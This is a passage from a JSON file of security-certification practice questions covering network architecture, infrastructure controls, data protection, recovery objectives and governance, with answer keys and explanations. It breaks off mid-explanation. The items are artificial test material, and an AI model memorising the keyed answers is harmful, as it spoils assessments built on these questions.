caching","correct":false}],"explanation":"Edge deployments keep processing on site near the data, so the branch continues when the WAN fails. Central cloud regions and cold sites depend on connectivity or take too long to activate.","reference":"Objective 3.1 - Architecture models"},{"id":"dx093","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A SaaS provider must guarantee that customer records from one region are stored and processed only within that region. Which pair of considerations drives the design?","options":[{"id":"A","text":"Throughput and packet loss","correct":false},{"id":"B","text":"Data sovereignty and data locality","correct":true},{"id":"C","text":"Licensing and patch cadence","correct":false},{"id":"D","text":"Session persistence and caching","correct":false}],"explanation":"Sovereignty is the legal requirement that data stays under the jurisdiction's rules, and locality is the technical placement that satisfies it. Performance and licensing do not address where the data resides.","reference":"Objective 3.1 - Architecture models"},{"id":"dx094","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A team virtualises forty servers onto one host to reduce hardware cost. Which risk increases MOST as a result?","options":[{"id":"A","text":"Physical theft of individual servers from the rack","correct":false},{"id":"B","text":"Having to patch each guest's firmware separately","correct":false},{"id":"C","text":"A single hypervisor compromise or host failure affects every guest on it","correct":true},{"id":"D","text":"Loss of network segmentation between the guests","correct":false}],"explanation":"Consolidation concentrates risk in one host: a hypervisor escape or hardware failure impacts all guests. Firmware patching and segmentation are handled at other layers.","reference":"Objective 3.1 - Architecture models"},{"id":"dx095","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A company uses a public cloud provider's managed database. Which statement correctly divides responsibility?","options":[{"id":"A","text":"The provider is responsible for the customer's data classification and access control decisions","correct":false},{"id":"B","text":"The provider patches and secures the database engine and host; the customer manages data and access","correct":true},{"id":"C","text":"The customer patches the underlying host operating system while the provider manages the data","correct":false},{"id":"D","text":"Responsibility is identical to running the same database on customer-owned hardware","correct":false}],"explanation":"Under the shared responsibility model the provider secures the managed service and infrastructure, while the customer owns data, identity, access and service configuration. Patching the host is the provider's task for a managed database.","reference":"Objective 3.1 - Architecture models"},{"id":"dx096","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"A public site must be reachable from anywhere, the application servers must accept traffic only from the load balancer, and the database must accept traffic only from the application tier. Which control enforces the middle rule?","options":[{"id":"A","text":"A security group on the application tier that allows only the load balancer's security group","correct":true},{"id":"B","text":"A host firewall on each server that allows all internal RFC1918 ranges","correct":false},{"id":"C","text":"A web application firewall in front of the public load balancer","correct":false},{"id":"D","text":"A site-to-site VPN between the web tier and the database tier","correct":false}],"explanation":"Referencing the load balancer's group makes the rule follow the actual source rather than a broad subnet, so only that path is permitted. Allowing all private ranges would permit any internal host.","reference":"Objective 3.2 - Infrastructure security"},{"id":"dx097","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"An organisation wants no inbound internet access to its servers, yet users must reach a web application. Which design meets this?","options":[{"id":"A","text":"A DMZ reverse proxy to back ends that accept only its connections","correct":true},{"id":"B","text":"A forward proxy configured on every customer's laptop","correct":false},{"id":"C","text":"A VPN client installed on each customer's device","correct":false},{"id":"D","text":"A NAT rule that publishes each back-end server directly","correct":false}],"explanation":"A reverse proxy terminates client connections and forwards them to back ends that trust only the proxy, so the back ends need no inbound internet path. A forward proxy serves outbound client traffic.","reference":"Objective 3.2 - Infrastructure security"},{"id":"dx098","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"Administrators need to reach production servers only through a single audited host that requires MFA. Which control is this?","options":[{"id":"A","text":"A bastion host or jump server","correct":true},{"id":"B","text":"A content filter on the administrators' subnet","correct":false},{"id":"C","text":"A reverse proxy in front of the servers","correct":false},{"id":"D","text":"A load balancer with source IP restrictions","correct":false}],"explanation":"A bastion concentrates administrative access into one audited choke point with strong authentication. Content filters inspect web traffic and reverse proxies front application traffic.","reference":"Objective 3.2 - Infrastructure security"},{"id":"dx099","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"An organisation wants to deny network access to any device that fails an endpoint-health check, regardless of whether the user's credentials are valid. Which technology enforces this?","options":[{"id":"A","text":"A web application firewall in front of the portal","correct":false},{"id":"B","text":"DNS Security Extensions on the internal zones","correct":false},{"id":"C","text":"Network access control with 802.1X and posture assessment","correct":true},{"id":"D","text":"A wireless intrusion prevention system on every floor","correct":false}],"explanation":"NAC with 802.1X and posture policy decides whether a port or wireless association is authorised based on identity and device state. A WAF protects applications, not network admission.","reference":"Objective 3.2 - Infrastructure security"},{"id":"dx100","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"A switch port in a lobby wall socket must carry only one approved device. Which pair of controls BEST enforces this?","options":[{"id":"A","text":"802.1X authentication and port security limiting MAC addresses","correct":true},{"id":"B","text":"DHCP snooping and dynamic ARP inspection on the switch","correct":false},{"id":"C","text":"A VLAN per floor and a content filter on the uplink","correct":false},{"id":"D","text":"A firewall rule for the lobby subnet and DNS filtering","correct":false}],"explanation":"802.1X requires the device to authenticate before the port is authorised, and port security limits which MAC addresses may appear, which together stop an unapproved device. DHCP snooping and DAI protect against spoofing, not admission.","reference":"Objective 3.2 - Infrastructure security"},{"id":"dx101","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"A firewall is configured with rules in this order: allow any to any on port 443, then deny specific malicious IPs on port 443. What is the flaw?","options":[{"id":"A","text":"The deny rules should be placed before the allow rule only for UDP","correct":false},{"id":"B","text":"The broad allow rule matches first, so the deny rules are never evaluated","correct":true},{"id":"C","text":"Port 443 should be blocked entirely","correct":false},{"id":"D","text":"The firewall needs a second default deny","correct":false}],"explanation":"Firewalls evaluate top-down and stop at the first match, so a permit-any rule above deny rules makes those denies unreachable. Specific denies must precede broad permits.","reference":"Objective 3.2 - Infrastructure security"},{"id":"dx102","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"A DMZ hosts a web server, a mail relay and a VPN concentrator. Which statement describes the intended security property of the DMZ?","options":[{"id":"A","text":"DMZ hosts are fully trusted because they sit behind the edge firewall","correct":false},{"id":"B","text":"Hosts in the DMZ are reachable from the internet but cannot freely reach the internal network","correct":true},{"id":"C","text":"The DMZ removes the need for host firewalls on the three servers","correct":false},{"id":"D","text":"The DMZ places all three services on the internal VLAN with users","correct":false}],"explanation":"The DMZ is a semi-trusted zone exposed to the internet, and rules restrict its outbound and inbound access to the internal network. It does not confer trust or remove the need for host hardening.","reference":"Objective 3.2 - Infrastructure security"},{"id":"dx103","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"An attacker poisons a resolver's cache so that bank.example resolves to an attacker address. Which control most directly protects clients from accepting forged answers?","options":[{"id":"A","text":"DNS over HTTPS","correct":false},{"id":"B","text":"A longer TTL on records","correct":false},{"id":"C","text":"DNSSEC validation","correct":true},{"id":"D","text":"Recursive resolver caching","correct":false}],"explanation":"DNSSEC signs records so a validating resolver can detect forged or altered answers. Encrypted transport hides the query but does not prove the answer is authentic.","reference":"Objective 3.2 - Infrastructure security"},{"id":"dx104","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"A recipient's mail server rejects messages that fail authentication and have no aligned identifier. Which combination of records makes that policy possible?","options":[{"id":"A","text":"An MX record and a matching PTR record for the mail server","correct":false},{"id":"B","text":"A CNAME for the mail host and a long TTL on the zone","correct":false},{"id":"C","text":"A TLS certificate on port 25 with opportunistic STARTTLS","correct":false},{"id":"D","text":"SPF or DKIM for authentication plus a DMARC policy of reject","correct":true}],"explanation":"SPF and DKIM provide the authentication results, and DMARC supplies the aligned policy that tells receivers what to do when authentication fails. MX and PTR records route mail but do not authenticate the sender domain.","reference":"Objective 3.2 - Infrastructure security"},{"id":"dx105","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"A wireless network must authenticate corporate laptops with client certificates and must not allow a shared pre-shared key. Which configuration fits?","options":[{"id":"A","text":"WPA3-Personal with a strong passphrase","correct":false},{"id":"B","text":"WPA3-Enterprise with EAP-TLS","correct":true},{"id":"C","text":"WEP with MAC filtering","correct":false},{"id":"D","text":"An open network with a captive portal","correct":false}],"explanation":"Enterprise mode with EAP-TLS authenticates each client by certificate and avoids a shared key. Personal mode uses one passphrase for everyone, and WEP is broken.","reference":"Objective 3.2 - Infrastructure security"},{"id":"dx106","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"An attacker connects a rogue DHCP server to an access port and starts handing out leases. Which switch feature mitigates this?","options":[{"id":"A","text":"DHCP snooping that only trusts DHCP offers on designated uplink ports","correct":true},{"id":"B","text":"Port mirroring of all access ports to a monitoring tool","correct":false},{"id":"C","text":"A limit of one MAC address on each access port","correct":false},{"id":"D","text":"VLAN pruning on the trunk links between switches","correct":false}],"explanation":"DHCP snooping classifies ports as trusted or untrusted and drops server messages from untrusted ports. Port mirroring and MAC limits do not validate DHCP responses.","reference":"Objective 3.2 - Infrastructure security"},{"id":"dx107","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"New servers are deployed from an image that disables SMBv1, removes unused services and sets a documented admin group. Which practice does the image represent?","options":[{"id":"A","text":"A compensating control for the disabled services","correct":false},{"id":"B","text":"A hardened configuration baseline","correct":true},{"id":"C","text":"A backout plan for the operating system image","correct":false},{"id":"D","text":"The output of a penetration test on the server","correct":false}],"explanation":"A baseline defines the approved, hardened configuration applied consistently to new systems. Compensating controls substitute for an unavailable control, which is a different concept.","reference":"Objective 3.2 - Infrastructure security"},{"id":"dx108","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"A network team must stop malicious payloads moving between the web tier and the database tier before they arrive, while keeping false positives from breaking normal traffic. Which placement is MOST appropriate?","options":[{"id":"A","text":"An inline IPS between the tiers, tuned for the application","correct":true},{"id":"B","text":"A passive network tap on the internet edge only","correct":false},{"id":"C","text":"Host-based antivirus on the database server","correct":false},{"id":"D","text":"An IDS on a SPAN port between the tiers","correct":false}],"explanation":"Inline inspection between internal tiers sees lateral traffic and can block it, with tuning to limit false positives. An edge tap alone cannot see internal movement.","reference":"Objective 3.2 - Infrastructure security"},{"id":"dx109","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"An organisation wants to detect attackers who probe a decoy service that no legitimate user would contact. Which control provides this?","options":[{"id":"A","text":"A web application firewall in blocking mode","correct":false},{"id":"B","text":"A spam filter on the mail gateway","correct":false},{"id":"C","text":"Full-disk encryption on endpoints","correct":false},{"id":"D","text":"A honeypot on an isolated segment with alerting","correct":true}],"explanation":"A honeypot is a decoy with no legitimate purpose, so any interaction is suspicious and should raise an alert. A WAF protects real applications, not decoys.","reference":"Objective 3.2 - Infrastructure security"},{"id":"dx110","type":"mcq-single","domain":"3.0","obj":"3.3","stem":"A data classification programme needs someone accountable for deciding who may access a dataset, someone who applies the controls day to day, and someone who curates its definitions. Which set of roles is this?","options":[{"id":"A","text":"Data owner, data custodian and data steward","correct":true},{"id":"B","text":"Data controller, data processor and data subject","correct":false},{"id":"C","text":"Data subject, data auditor and data broker","correct":false},{"id":"D","text":"Data owner, data subject and data processor","correct":false}],"explanation":"The owner is accountable for the data and its access decisions, the custodian operates the controls such as backups and permissions, and the steward maintains definitions and quality. Controller and processor are legal roles under privacy law, not the internal accountability trio.","reference":"Objective 3.3 - Data protection"},{"id":"dx111","type":"mcq-single","domain":"3.0","obj":"3.3","stem":"A file containing customer bank details is emailed to a personal address. A control inspects the message, matches a pattern and blocks it. Which control is this?","options":[{"id":"A","text":"Data loss prevention","correct":true},{"id":"B","text":"A web application firewall","correct":false},{"id":"C","text":"An intrusion prevention system","correct":false},{"id":"D","text":"Endpoint detection and response","correct":false}],"explanation":"DLP inspects content for sensitive patterns and enforces policy across email, endpoints and cloud services. A WAF and IPS act on traffic behaviour, not on data classification.","reference":"Objective 3.3 - Data protection"},{"id":"dx112","type":"mcq-single","domain":"3.0","obj":"3.3","stem":"A hard drive that stored regulated data is being retired. Which action BEST satisfies secure disposal?","options":[{"id":"A","text":"A quick format of the drive before resale","correct":false},{"id":"B","text":"Cryptographic erasure or destruction, with a certificate","correct":true},{"id":"C","text":"Deleting the files and emptying the recycle bin","correct":false},{"id":"D","text":"A single-pass overwrite of the user data folders","correct":false}],"explanation":"Sanitisation must make data irrecoverable, which cryptographic erasure or physical destruction with documented proof achieves. Quick format and file deletion leave recoverable remnants.","reference":"Objective 3.3 - Data protection"},{"id":"dx113","type":"mcq-single","domain":"3.0","obj":"3.3","stem":"An e-commerce database must stop holding real card numbers. The payment service must still be able to retrieve the original number when a refund is processed. Which technique fits BEST?","options":[{"id":"A","text":"Masking the number so only the last four digits are shown","correct":false},{"id":"B","text":"Hashing the card number with SHA-256","correct":false},{"id":"C","text":"Tokenization with a secured vault that maps tokens to card numbers","correct":true},{"id":"D","text":"Storing the number in a password-protected spreadsheet","correct":false}],"explanation":"Tokenization replaces the card number with a token and keeps the original in a protected vault, so the database no longer holds card data but the payment service can still detokenize. Masking only hides digits on display, hashing cannot be reversed, and a spreadsheet is not a control.","reference":"Objective 3.3 - Data protection"},{"id":"dx114","type":"mcq-single","domain":"3.0","obj":"3.3","stem":"A multinational stores EU customer data in a US region because it is cheaper. Which requirement is being violated?","options":[{"id":"A","text":"Data sovereignty and residency obligations","correct":true},{"id":"B","text":"Data integrity controls on the storage tier","correct":false},{"id":"C","text":"Availability requirements in the provider SLA","correct":false},{"id":"D","text":"Non-repudiation of customer transactions","correct":false}],"explanation":"Storing regulated data outside the jurisdiction it was collected in breaches residency rules even if the storage is technically secure. Integrity and availability are separate properties.","reference":"Objective 3.3 - Data protection"},{"id":"dx115","type":"mcq-single","domain":"3.0","obj":"3.3","stem":"An organisation wants a document to remain readable only by specific people even after it is downloaded and copied elsewhere. Which technology fits BEST?","options":[{"id":"A","text":"Full-disk encryption on each recipient's laptop","correct":false},{"id":"B","text":"A password-protected shared folder on the file server","correct":false},{"id":"C","text":"Information rights management that travels with the file and enforces access","correct":true},{"id":"D","text":"Network segmentation between departments","correct":false}],"explanation":"IRM keeps the policy attached to the file so access is enforced wherever it goes. Disk encryption protects a device, not a document after it is shared.","reference":"Objective 3.3 - Data protection"},{"id":"dx116","type":"mcq-single","domain":"3.0","obj":"3.3","stem":"A records-retention policy requires that legal hold overrides normal deletion. What must the system do when a hold is applied?","options":[{"id":"A","text":"Delete the data at the normal retention date regardless of the hold","correct":false},{"id":"B","text":"Move the data to a public archive so counsel can access it","correct":false},{"id":"C","text":"Preserve the data beyond its normal retention period until the hold is released","correct":true},{"id":"D","text":"Encrypt the data and discard the key to prevent tampering","correct":false}],"explanation":"A legal hold suspends destruction because the data may be required as evidence. Normal retention continues only after the hold is lifted.","reference":"Objective 3.3 - Data protection"},{"id":"dx117","type":"mcq-single","domain":"3.0","obj":"3.4","stem":"A service has an RTO of two hours and an RPO of fifteen minutes. A storage failure destroys four hours of transactions. Which statement is correct?","options":[{"id":"A","text":"Both objectives are met if the service returns within two hours","correct":false},{"id":"B","text":"The recovery time objective is breached but the recovery point is met","correct":false},{"id":"C","text":"Neither objective applies, because storage failures are excluded","correct":false},{"id":"D","text":"The recovery point objective is breached, and the service must still be restored within two hours","correct":true}],"explanation":"Four hours of lost data exceeds the fifteen-minute RPO, so the data objective is breached, while the two-hour restoration limit still governs recovery time. The two objectives measure different things.","reference":"Objective 3.4 - Resilience and recovery"},{"id":"dx118","type":"mcq-single","domain":"3.0","obj":"3.4","stem":"A recovery site has power, cooling and network links but no servers until they are delivered from a vendor. Which site type is this, and what is the trade-off?","options":[{"id":"A","text":"Warm site, moderate cost and hours to recover","correct":false},{"id":"B","text":"Cold site, lowest cost but longest recovery time","correct":true},{"id":"C","text":"Hot site, highest cost and near-immediate recovery","correct":false},{"id":"D","text":"Mobile site, no trade-off","correct":false}],"explanation":"A cold site provides only the facility, so hardware must be procured and installed before recovery can begin, which takes the longest. Hot and warm sites pre-provision servers and data.","reference":"Objective 3.4 - Resilience and recovery"},{"id":"dx119","type":"mcq-single","domain":"3.0","obj":"3.4","stem":"A backup strategy keeps three copies of data on two different media types, with one copy off site. Which risk does the off-site copy primarily address?","options":[{"id":"A","text":"Bit rot developing within a single tape over time","correct":false},{"id":"B","text":"Slow restore performance from the primary backup array","correct":false},{"id":"C","text":"Backup jobs overrunning the nightly backup window","correct":false},{"id":"D","text":"Loss of both on-site copies through a site-wide event such as fire or ransomware","correct":true}],"explanation":"Off-site copies survive events that destroy the primary site, including ransomware that encrypts connected systems. Performance and media degradation are addressed by other parts of the strategy.","reference":"Objective 3.4 - Resilience and recovery"},{"id":"dx120","type":"mcq-single","domain":"3.0","obj":"3.4","stem":"Ransomware encrypts the production file servers and also the backup repository that was mounted with write access. Which change would have prevented the backup loss?","options":[{"id":"A","text":"A longer backup window so every job completes","correct":false},{"id":"B","text":"More frequent backups to the same repository","correct":false},{"id":"C","text":"Immutable or offline backups that cannot be altered","correct":true},{"id":"D","text":"Encrypting the backup repository at rest","correct":false}],"explanation":"Immutability or offline copies remove the write path the ransomware used. More frequent backups to the same reachable repository would be encrypted too.","reference":"Objective 3.4 - Resilience and recovery"},{"id":"dx121","type":"mcq-single","domain":"3.0","obj":"3.4","stem":"Two datacentres run the same application with synchronous replication and automatic failover. Which resilience property does this provide?","options":[{"id":"A","text":"A cold standby with a long recovery time","correct":false},{"id":"B","text":"High availability with a short recovery time and minimal data loss","correct":true},{"id":"C","text":"Data sovereignty across two legal jurisdictions","correct":false},{"id":"D","text":"Non-repudiation of every replicated transaction","correct":false}],"explanation":"Active-active or active-passive sites with synchronous replication keep the service available through a site failure with near-zero data loss. A cold site provides neither speed nor current data.","reference":"Objective 3.4 - Resilience and recovery"},{"id":"dx122","type":"mcq-single","domain":"3.0","obj":"3.4","stem":"A building loses mains power but servers continue to run for eight minutes before shutting down cleanly. Which component provided the eight minutes?","options":[{"id":"A","text":"A diesel generator","correct":false},{"id":"B","text":"An uninterruptible power supply","correct":true},{"id":"C","text":"A redundant power supply unit","correct":false},{"id":"D","text":"A surge protector","correct":false}],"explanation":"A UPS supplies battery power for a short ride-through period so systems can shut down cleanly or the generator can start. A generator supplies long-term power, and a redundant PSU only protects against a single supply failure.","reference":"Objective 3.4 - Resilience and recovery"},{"id":"dx123","type":"mcq-single","domain":"4.0","obj":"4.1","stem":"A network-monitoring tool can read device statistics on every switch because all of them still use the vendor's default read-only community string. Which hardening step addresses this?","options":[{"id":"A","text":"Disable all monitoring on the switches until a new tool is chosen","correct":false},{"id":"B","text":"Replace the default SNMP community strings with unique strong values or move to SNMPv3","correct":true},{"id":"C","text":"Change the switch enable password but leave SNMP as it is","correct":false},{"id":"D","text":"Move SNMP traffic to a different VLAN with the same community string","correct":false}],"explanation":"Default community strings are public knowledge, so SNMPv1/v2c must use unique secrets and preferably SNMPv3 with authentication and encryption. Changing the enable password or the VLAN does not affect community-string access.","reference":"Objective 4.1 - Security techniques"},{"id":"dx124","type":"mcq-single","domain":"4.0","obj":"4.1","stem":"Staff use personal phones for corporate mail. The security team must keep company data inside a managed container that can be wiped without erasing personal photos. Which capability is required?","options":[{"id":"A","text":"Full-device encryption enforced on every phone","correct":false},{"id":"B","text":"A corporate VPN client on every phone","correct":false},{"id":"C","text":"MDM with containerisation or a work profile","correct":true},{"id":"D","text":"A remote wipe policy that resets the whole device","correct":false}],"explanation":"Containerisation separates corporate data into a managed profile so a selective wipe removes only work data. Full-device encryption and passcodes protect the phone but do not provide separation or selective wipe.","reference":"Objective 4.1 - Security techniques"},{"id":"dx125","type":"mcq-single","domain":"4.0","obj":"4.2","stem":"A vulnerability scan finds a server that nobody in IT recognises, and no asset record lists an owner. Which asset management failure does this expose?","options":[{"id":"A","text":"Incomplete inventory with no ownership or assignment record","correct":true},{"id":"B","text":"Insufficient backup frequency for the server","correct":false},{"id":"C","text":"Missing network segmentation for the subnet","correct":false},{"id":"D","text":"A weak password policy for local accounts","correct":false}],"explanation":"An unrecorded device means the inventory is incomplete, and the absence of an owner means assignment was never done, so nobody is accountable for patching or decommissioning it. The other options describe different control areas.","reference":"Objective 4.2 - Asset management"},{"id":"dx126","type":"mcq-single","domain":"4.0","obj":"4.2","stem":"An employee leaves the company but keeps a laptop and a hardware token for three weeks because no return step exists. Which life-cycle phase failed?","options":[{"id":"A","text":"Offboarding and asset return within the assignment phase","correct":true},{"id":"B","text":"Acquisition and procurement of the token","correct":false},{"id":"C","text":"Monitoring and asset tracking of active tokens","correct":false},{"id":"D","text":"Disposal and decommissioning of old tokens","correct":false}],"explanation":"Returning equipment at offboarding is the reverse of assignment. Procurement is where assets are bought, monitoring is ongoing use, and disposal is destruction at end of life.","reference":"Objective 4.2 - Asset management"},{"id":"dx127","type":"mcq-single","domain":"4.0","obj":"4.2","stem":"A hard drive leaves the organisation with a certificate stating it was cryptographically erased, and the asset record is updated. Which pair of life-cycle phases is shown?","options":[{"id":"A","text":"Acquisition and assignment","correct":false},{"id":"B","text":"Disposal and record update","correct":true},{"id":"C","text":"Monitoring and auditing","correct":false},{"id":"D","text":"Procurement and provisioning","correct":false}],"explanation":"The certificate documents secure disposal of the media, and the record change closes the asset's life cycle. Assignment and monitoring happen while the asset is in service.","reference":"Objective 4.2 - Asset management"},{"id":"dx128","type":"mcq-single","domain":"4.0","obj":"4.3","stem":"A vulnerability scanner reports 400 findings on a subnet, and the team suspects many are false positives. Which step should come FIRST before opening remediation tickets?","options":[{"id":"A","text":"Patch every finding in report order, starting with the first host","correct":false},{"id":"B","text":"Suppress all findings on that subnet until the next quarter","correct":false},{"id":"C","text":"Validate the findings with credentialed scans or manual checks and de-duplicate them","correct":true},{"id":"D","text":"Rebuild every host on the subnet from the gold image","correct":false}],"explanation":"Validation establishes whether findings are real and reachable, and de-duplication collapses repeats, so remediation effort targets actual risk. Suppressing findings wholesale hides real vulnerabilities.","reference":"Objective 4.3 - Vulnerability management"},{"id":"dx129","type":"mcq-single","domain":"4.0","obj":"4.4","stem":"Logs from firewalls, endpoints and applications show timestamps that differ by up to forty minutes, which breaks correlation in the SIEM. Which control fixes this?","options":[{"id":"A","text":"Increase the SIEM's storage and retention capacity","correct":false},{"id":"B","text":"Synchronise all sources to trusted NTP servers in a consistent time zone","correct":true},{"id":"C","text":"Collect logs less frequently to reduce skew","correct":false},{"id":"D","text":"Move the SIEM to a cloud-hosted instance","correct":false}],"explanation":"Correlation depends on consistent timestamps, so every source must synchronise to the same time reference. Storage and collection frequency do not fix clock skew.","reference":"Objective 4.4 - Alerting and monitoring"},{"id":"dx130","type":"mcq-single","domain":"4.0","obj":"4.4","stem":"Analysts repeat the same five manual steps for every phishing report. Which technology automates the collection and enrichment while keeping a human approval gate?","options":[{"id":"A","text":"A signature update to the mail filter","correct":false},{"id":"B","text":"A SOAR playbook with an approval step","correct":true},{"id":"C","text":"A network access control policy","correct":false},{"id":"D","text":"A longer log retention period","correct":false}],"explanation":"SOAR orchestrates the steps across tools and can pause for approval before destructive actions. A mail-filter signature blocks messages but does not automate the triage workflow.","reference":"Objective 4.4 - Alerting and monitoring"},{"id":"dx131","type":"mcq-single","domain":"4.0","obj":"4.5","stem":"A laptop that fails its endpoint-health check is placed on a restricted VLAN with only remediation resources. Which capability performs this?","options":[{"id":"A","text":"A web application firewall with a blocking rule","correct":false},{"id":"B","text":"A network intrusion detection sensor","correct":false},{"id":"C","text":"Network access control with a remediation or quarantine VLAN","correct":true},{"id":"D","text":"A reverse proxy with TLS inspection","correct":false}],"explanation":"NAC evaluates posture and can assign a restricted VLAN until the device is compliant. A WAF protects applications, and an IDS only reports.","reference":"Objective 4.5 - Enterprise capability hardening"},{"id":"dx132","type":"mcq-single","domain":"4.0","obj":"4.5","stem":"An organisation wants to detect malicious traffic without the risk of a false positive breaking production, but still wants the ability to block manually. Which deployment fits BEST?","options":[{"id":"A","text":"An inline intrusion prevention system in blocking mode from day one","correct":false},{"id":"B","text":"A host-based firewall with default deny","correct":false},{"id":"C","text":"An intrusion detection system in passive mode with an alerting and escalation path","correct":true},{"id":"D","text":"A honeypot on the production VLAN","correct":false}],"explanation":"Passive IDS observes and alerts without sitting in the traffic path, so a false positive cannot drop legitimate traffic. Inline blocking is appropriate only after tuning.","reference":"Objective 4.5 - Enterprise capability hardening"},{"id":"dx133","type":"mcq-single","domain":"4.0","obj":"4.6","stem":"A contractor needs access to one project folder for six weeks and must lose access automatically at the end. Which approach fits BEST?","options":[{"id":"A","text":"A standing role with quarterly review","correct":false},{"id":"B","text":"A shared local administrator account","correct":false},{"id":"C","text":"A time-bound role assignment with an expiry date","correct":true},{"id":"D","text":"A permanent exception in the firewall","correct":false}],"explanation":"A time-bound assignment constrains the access to the period it is needed and expires without human action. Quarterly review leaves the rights in place far too long.","reference":"Objective 4.6 - Identity and access management"},{"id":"dx134","type":"mcq-single","domain":"4.0","obj":"4.6","stem":"An organisation wants administrators to stop typing passwords entirely while keeping phishing resistance. Which approach fits BEST?","options":[{"id":"A","text":"Longer passwords with quarterly rotation","correct":false},{"id":"B","text":"FIDO2 security keys or passkeys bound to the origin","correct":true},{"id":"C","text":"TOTP codes sent by email","correct":false},{"id":"D","text":"Security questions at each login","correct":false}],"explanation":"FIDO2 credentials are bound to the site origin, cannot be replayed by a phishing proxy, and remove the shared secret. TOTP and security questions remain phishable.","reference":"Objective 4.6 - Identity and access management"},{"id":"dx135","type":"mcq-single","domain":"4.0","obj":"4.7","stem":"A script automatically disables an account when it detects a suspicious login, but the action must not touch break-glass accounts. Which design element prevents that?","options":[{"id":"A","text":"A faster execution schedule for the playbook","correct":false},{"id":"B","text":"A longer log retention period in the SIEM","correct":false},{"id":"C","text":"An approval step after the action has already run","correct":false},{"id":"D","text":"An exclusion list and guardrails tested before go-live","correct":true}],"explanation":"Automation needs bounded scope: exclusions for protected accounts and guardrails that were tested, so unintended actions cannot lock out emergency access. Speed and retention do not change what the script is allowed to do.","reference":"Objective 4.7 - Automation and orchestration"},{"id":"dx136","type":"mcq-single","domain":"4.0","obj":"4.8","stem":"A phishing email is reported by a user. The mailbox shows the message was opened and a credential was entered on the linked page. Which action belongs to CONTAINMENT rather than to eradication?","options":[{"id":"A","text":"Reimage the mail server and restore mailboxes from backup","correct":false},{"id":"B","text":"Remove the malicious message from every mailbox via the gateway","correct":false},{"id":"C","text":"Interview the user and document the campaign timeline","correct":false},{"id":"D","text":"Reset the credential, revoke active sessions and block the sender domain","correct":true}],"explanation":"Containment limits the spread and blocks the attacker's current access - credential reset, session revocation and blocking the sender. Removing the attachment from the gateway prevents further exposure but does not address the compromised account.","reference":"Objective 4.8 - Incident response"},{"id":"dx137","type":"mcq-single","domain":"4.0","obj":"4.9","stem":"An investigator arrives at a running server that is suspected of compromise. Which evidence should be collected FIRST?","options":[{"id":"A","text":"Volatile memory and running process and network state","correct":true},{"id":"B","text":"A forensic image of the system disk","correct":false},{"id":"C","text":"The most recent backup tapes","correct":false},{"id":"D","text":"Printed copies of the configuration files","correct":false}],"explanation":"Order of volatility means collecting the data that disappears first - memory, running processes and network connections - before shutdown. Disk images and backups survive longer.","reference":"Objective 4.9 - Investigative data sources"},{"id":"dx138","type":"mcq-single","domain":"5.0","obj":"5.1","stem":"A document states that customer records must be encrypted at rest using AES-256 and rotated annually. Which type of governance artifact is this?","options":[{"id":"A","text":"Policy","correct":false},{"id":"B","text":"Standard","correct":true},{"id":"C","text":"Guideline","correct":false},{"id":"D","text":"Procedure","correct":false}],"explanation":"A standard specifies a mandatory, measurable requirement such as algorithm and rotation interval. A policy states intent at a high level, and a procedure gives step-by-step instructions.","reference":"Objective 5.1 - Security governance"},{"id":"dx139","type":"mcq-single","domain":"5.0","obj":"5.1","stem":"A business unit cannot meet the new MFA deadline. Which governance process should record the decision to defer and who accepted the exposure?","options":[{"id":"A","text":"An informal email to the security team noting the delay","correct":false},{"id":"B","text":"A silent extension of the deadline for that business unit","correct":false},{"id":"C","text":"A documented policy exception with risk acceptance by the appropriate owner","correct":true},{"id":"D","text":"A change to the audit scope so the unit is excluded","correct":false}],"explanation":"An exception is a formal, time-bound deviation approved by the risk owner so the exposure is visible and can be tracked. Informal deferral leaves the risk unmanaged and unauditable.","reference":"Objective 5.1 - Security governance"},{"id":"dx140","type":"mcq-single","domain":"5.0","obj":"5.1","stem":"A board wants a single statement of intent covering acceptable use of company systems, with no technical detail. Which artifact should it approve?","options":[{"id":"A","text":"Standard operating procedure for laptops","correct":false},{"id":"B","text":"Configuration baseline","correct":false},{"id":"C","text":"Business impact analysis","correct":false},{"id":"D","text":"Acceptable use policy","correct":true}],"explanation":"A policy states management intent and expected behaviour at a high level. Procedures and baselines translate that intent into technical detail.","reference":"Objective 5.1 - Security governance"},{"id":"dx141","type":"mcq-single","domain":"5.0","obj":"5.1","stem":"An organisation defines four data classifications and the handling rules that apply to each. Which governance element do the handling rules belong to?","options":[{"id":"A","text":"The data classification policy and its supporting standards","correct":true},{"id":"B","text":"The incident response plan and its playbooks","correct":false},{"id":"C","text":"The service level agreement with the data owner","correct":false},{"id":"D","text":"The disaster recovery plan and its runbooks","correct":false}],"explanation":"Classification and the handling rules for each class are governance artifacts that tell staff how data must be stored, shared and destroyed. IR and DR plans describe response and recovery, not routine handling.","reference":"Objective 5.1 - Security governance"},{"id":"dx142","type":"mcq-single","domain":"5.0","obj":"5.1","stem":"A security steering committee includes the CIO, the CFO, the head of legal and a business-unit director. Which governance purpose does this composition serve?","options":[{"id":"A","text":"Faster approval of technical changes by IT alone","correct":false},{"id":"B","text":"Fewer internal and external audits each year","correct":false},{"id":"C","text":"Cross-functional oversight and accountable risk decisions","correct":true},{"id":"D","text":"Delegating all risk acceptance to the security team","correct":false}],"explanation":"Governance requires the functions that own risk, money and legal obligations to make and record decisions together. It does not replace policies or technical execution.","reference":"Objective 5.1 - Security governance"},{"id":"dx143","type":"mcq-single","domain":"5.0","obj":"5.2","stem":"An asset worth $200,000 has an exposure factor of 25% for a particular flood scenario, and that flood is expected once every five years. What is the annualised loss expectancy?","options":[{"id":"A","text":"$50,000","correct":false},{"id":"B","text":"$40,000","correct":false},{"id":"C","text":"$200,000","correct":false},{"id":"D","text":"$10,000","correct":true}],"explanation":"SLE 